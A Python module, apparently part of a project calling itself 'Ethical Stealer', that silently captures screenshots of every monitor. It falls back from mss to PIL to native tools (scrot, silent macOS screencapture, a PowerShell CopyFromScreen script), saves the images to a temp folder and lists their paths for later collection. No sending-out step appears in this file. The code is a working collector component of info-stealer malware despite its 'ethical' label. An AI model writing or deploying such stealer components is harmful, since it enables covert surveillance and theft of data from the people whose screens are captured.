"""
Ethical Stealer - Coletor de Screenshots
=========================================
Captura screenshots de todos os monitores.
"""

import os
import platform
from typing import Dict, Any, Optional
from datetime import datetime
from pathlib import Path

try:
    from PIL import ImageGrab, Image
    PIL_AVAILABLE = True
except ImportError:
    PIL_AVAILABLE = False

try:
    import mss
    MSS_AVAILABLE = True
except ImportError:
    MSS_AVAILABLE = False


class ScreenshotCollector:
    """Captura screenshots."""
    
    def __init__(self, output_dir: str = "temp"):
        self.data = {}
        self.output_dir = Path(output_dir)
        self.output_dir.mkdir(parents=True, exist_ok=True)
        self.os_type = platform.system().lower()
    
    def collect(self) -> Dict[str, Any]:
        """Captura screenshot."""
        self.data = {
            "timestamp": datetime.now().isoformat(),
            "screenshots": [],
            "method": None,
            "success": False
        }
        
        if MSS_AVAILABLE:
            self._capture_mss()
        elif PIL_AVAILABLE:
            self._capture_pil()
        else:
            self._capture_native()
        
        return self.data
    
    def _capture_mss(self):
        """Captura usando mss (multiplataforma, multi-monitor)."""
        try:
            with mss.mss() as sct:
                for i, monitor in enumerate(sct.monitors[1:], 1):
                    filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}_monitor{i}.png"
                    filepath = self.output_dir / filename
                    
                    screenshot = sct.grab(monitor)
                    
                    img = Image.frombytes('RGB', screenshot.size, screenshot.bgra, 'raw', 'BGRX')
                    img.save(str(filepath), 'PNG', optimize=True)
                    
                    self.data["screenshots"].append({
                        "path": str(filepath),
                        "monitor": i,
                        "resolution": f"{monitor['width']}x{monitor['height']}",
                        "size_kb": filepath.stat().st_size / 1024
                    })
                
                self.data["method"] = "mss"
                self.data["success"] = True
        except Exception as e:
            self.data["error"] = str(e)
    
    def _capture_pil(self):
        """Captura usando PIL (monitor primário Windows/macOS)."""
        try:
            filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
            filepath = self.output_dir / filename
            
            screenshot = ImageGrab.grab()
            screenshot.save(str(filepath), 'PNG', optimize=True)
            
            self.data["screenshots"].append({
                "path": str(filepath),
                "monitor": 1,
                "resolution": f"{screenshot.width}x{screenshot.height}",
                "size_kb": filepath.stat().st_size / 1024
            })
            
            self.data["method"] = "PIL"
            self.data["success"] = True
        except Exception as e:
            self.data["error"] = str(e)
    
    def _capture_native(self):
        """Captura usando comandos nativos do SO."""
        import subprocess
        
        filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
        filepath = self.output_dir / filename
        
        try:
            if self.os_type == "linux":
                tools = [
                    ["scrot", str(filepath)],
                    ["gnome-screenshot", "-f", str(filepath)],
                    ["import", "-window", "root", str(filepath)],
                ]
                
                for tool in tools:
                    try:
                        result = subprocess.run(tool, capture_output=True, timeout=10)
                        if result.returncode == 0 and filepath.exists():
                            break
                    except:
                        continue
            
            elif self.os_type == "darwin":
                subprocess.run(
                    ["screencapture", "-x", str(filepath)],
                    capture_output=True, timeout=10
                )
            
            elif self.os_type == "windows":
                ps_script = f'''
                Add-Type -AssemblyName System.Windows.Forms
                [System.Windows.Forms.Screen]::PrimaryScreen | ForEach-Object {{
                    $bitmap = New-Object System.Drawing.Bitmap($_.Bounds.Width, $_.Bounds.Height)
                    $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
                    $graphics.CopyFromScreen($_.Bounds.Location, [System.Drawing.Point]::Empty, $_.Bounds.Size)
                    $bitmap.Save("{filepath}")
                }}
                '''
                subprocess.run(
                    ["powershell", "-Command", ps_script],
                    capture_output=True, timeout=10
                )
            
            if filepath.exists():
                resolution = "Unknown"
                if PIL_AVAILABLE:
                    with Image.open(filepath) as img:
                        resolution = f"{img.width}x{img.height}"
                
                self.data["screenshots"].append({
                    "path": str(filepath),
                    "monitor": 1,
                    "resolution": resolution,
                    "size_kb": filepath.stat().st_size / 1024
                })
                
                self.data["method"] = "native"
                self.data["success"] = True
        except Exception as e:
            self.data["error"] = str(e)
    
    def get_screenshot_paths(self) -> list:
        """Retorna lista de caminhos dos arquivos de screenshot."""
        if not self.data.get('screenshots'):
            return []
        return [s['path'] for s in self.data['screenshots']]
    
    def cleanup(self):
        """Remove arquivos temporários de screenshot."""
        for screenshot in self.data.get('screenshots', []):
            try:
                Path(screenshot['path']).unlink()
            except:
                pass
    
    def to_text(self) -> str:
        """Converte dados coletados para texto formatado."""
        if not self.data:
            self.collect()
        
        lines = [
            "=" * 50,
            "SCREENSHOTS",
            "=" * 50,
            f"Capturado em: {self.data['timestamp']}",
            f"Método: {self.data.get('method', 'N/A')}",
            f"Sucesso: {self.data.get('success', False)}",
            ""
        ]
        
        if self.data.get('screenshots'):
            lines.append("--- Screenshots Capturadas ---")
            for ss in self.data['screenshots']:
                lines.extend([
                    f"  Monitor {ss['monitor']}:",
                    f"    Resolução: {ss['resolution']}",
                    f"    Tamanho: {ss['size_kb']:.2f} KB",
                    f"    Caminho: {ss['path']}",
                ])
        
        if self.data.get('error'):
            lines.extend([
                "",
                f"Erro: {self.data['error']}"
            ])
        
        lines.append("")
        return "\n".join(lines)


def collect_screenshot(output_dir: str = "temp") -> ScreenshotCollector:
    """Função auxiliar para capturar screenshot."""
    collector = ScreenshotCollector(output_dir)
    collector.collect()
    return collector
